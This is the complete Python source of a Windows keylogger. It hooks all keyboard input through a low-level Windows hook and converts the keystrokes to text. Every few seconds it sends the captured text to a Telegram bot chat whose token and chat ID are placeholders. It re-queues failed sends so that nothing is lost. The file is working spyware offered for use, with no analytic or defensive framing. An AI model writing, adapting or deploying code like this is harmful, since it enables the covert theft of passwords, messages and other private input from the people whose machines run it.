# keylogger.py
# pip install requests
# run: python keylogger.py

import ctypes
import ctypes.wintypes as w
import threading
import time
import requests
from collections import deque

# ========== CONFIG ==========
BOT_TOKEN = "BOT_TOKEN"		#From BotFather
CHAT_ID   = "CHAT_ID"		#You'r Chat ID	(Only You Can Use)
INTERVAL  = 5           	# seconds
# ===========================

user32 = ctypes.WinDLL("user32", use_last_error=True)
kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)

WH_KEYBOARD_LL = 13
WM_KEYDOWN = 0x0100
WM_SYSKEYDOWN = 0x0104
HC_ACTION = 0

class KBDLLHOOKSTRUCT(ctypes.Structure):
    _fields_ = [
        ("vkCode", w.DWORD),
        ("scanCode", w.DWORD),
        ("flags", w.DWORD),
        ("time", w.DWORD),
        ("dwExtraInfo", ctypes.POINTER(ctypes.c_ulong)),
    ]

LowLevelKeyboardProc = ctypes.WINFUNCTYPE(
    ctypes.c_long, ctypes.c_int, w.WPARAM, w.LPARAM
)

GetModuleHandleW = kernel32.GetModuleHandleW
GetModuleHandleW.restype = w.HMODULE
GetModuleHandleW.argtypes = [w.LPCWSTR]

SetWindowsHookExW = user32.SetWindowsHookExW
SetWindowsHookExW.restype = w.HHOOK
SetWindowsHookExW.argtypes = [ctypes.c_int, LowLevelKeyboardProc, w.HINSTANCE, w.DWORD]

CallNextHookEx = user32.CallNextHookEx
CallNextHookEx.restype = ctypes.c_long
CallNextHookEx.argtypes = [w.HHOOK, ctypes.c_int, w.WPARAM, w.LPARAM]

UnhookWindowsHookEx = user32.UnhookWindowsHookEx
UnhookWindowsHookEx.argtypes = [w.HHOOK]

GetMessageW = user32.GetMessageW
TranslateMessage = user32.TranslateMessage
DispatchMessageW = user32.DispatchMessageW

ToUnicode = user32.ToUnicode
GetKeyboardState = user32.GetKeyboardState

buffer = deque()
lock = threading.Lock()
hook = None
running = True

# numpad + specials
VK_MAP = {
    0x0D: "\n", 0x20: " ", 0x09: "\t", 0x08: "[BS]",
    0x10: "[SHIFT]", 0xA0: "[SHIFT]", 0xA1: "[SHIFT]",
    0x11: "[CTRL]", 0xA2: "[CTRL]", 0xA3: "[CTRL]",
    0x12: "[ALT]", 0xA4: "[ALT]", 0xA5: "[ALT]",
    0x1B: "[ESC]", 0x2E: "[DEL]",
    0x25: "[LEFT]", 0x27: "[RIGHT]", 0x26: "[UP]", 0x28: "[DOWN]",
    # numpad
    0x60: "0", 0x61: "1", 0x62: "2", 0x63: "3", 0x64: "4",
    0x65: "5", 0x66: "6", 0x67: "7", 0x68: "8", 0x69: "9",
    0x6E: ".", 0x6B: "+", 0x6D: "-", 0x6A: "*", 0x6F: "/",
}

def vk_to_char(vk, scan):
    if vk in VK_MAP:
        return VK_MAP[vk]
    state = (ctypes.c_ubyte * 256)()
    GetKeyboardState(state)
    buf = ctypes.create_unicode_buffer(8)
    n = ToUnicode(vk, scan, state, buf, 8, 0)
    if n > 0:
        return buf.value
    return f"[{vk:02X}]"

@LowLevelKeyboardProc
def keyboard_proc(nCode, wParam, lParam):
    global running
    if nCode == HC_ACTION and wParam in (WM_KEYDOWN, WM_SYSKEYDOWN):
        kb = ctypes.cast(lParam, ctypes.POINTER(KBDLLHOOKSTRUCT)).contents
        if kb.vkCode == 0x1B:          # ESC stops
            running = False
            user32.PostQuitMessage(0)
            return 1
        ch = vk_to_char(kb.vkCode, kb.scanCode)
        with lock:
            buffer.append(ch)
    return CallNextHookEx(hook, nCode, wParam, lParam)

def send_telegram(text):
    if not text:
        return True
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    try:
        r = requests.post(url, data={
            "chat_id": CHAT_ID,
            "text": text[:4000]
        }, timeout=15)
        return r.status_code == 200
    except Exception as e:
        print("send error:", e)
        return False

def reporter():
    while running:
        time.sleep(INTERVAL)
        with lock:
            if not buffer:
                continue
            batch = "".join(buffer)
            buffer.clear()
        if batch:
            if not send_telegram(batch):
                # put back on failure so nothing is lost
                with lock:
                    buffer.appendleft(batch)

def main():
    global hook
    hmod = GetModuleHandleW(None)
    hook = SetWindowsHookExW(WH_KEYBOARD_LL, keyboard_proc, hmod, 0)
    if not hook:
        print("Hook failed – run as admin?")
        return

    t = threading.Thread(target=reporter, daemon=True)
    t.start()

    msg = w.MSG()
    while running and GetMessageW(ctypes.byref(msg), None, 0, 0):
        TranslateMessage(ctypes.byref(msg))
        DispatchMessageW(ctypes.byref(msg))

    UnhookWindowsHookEx(hook)
    print("stopped")

if __name__ == "__main__":
    main()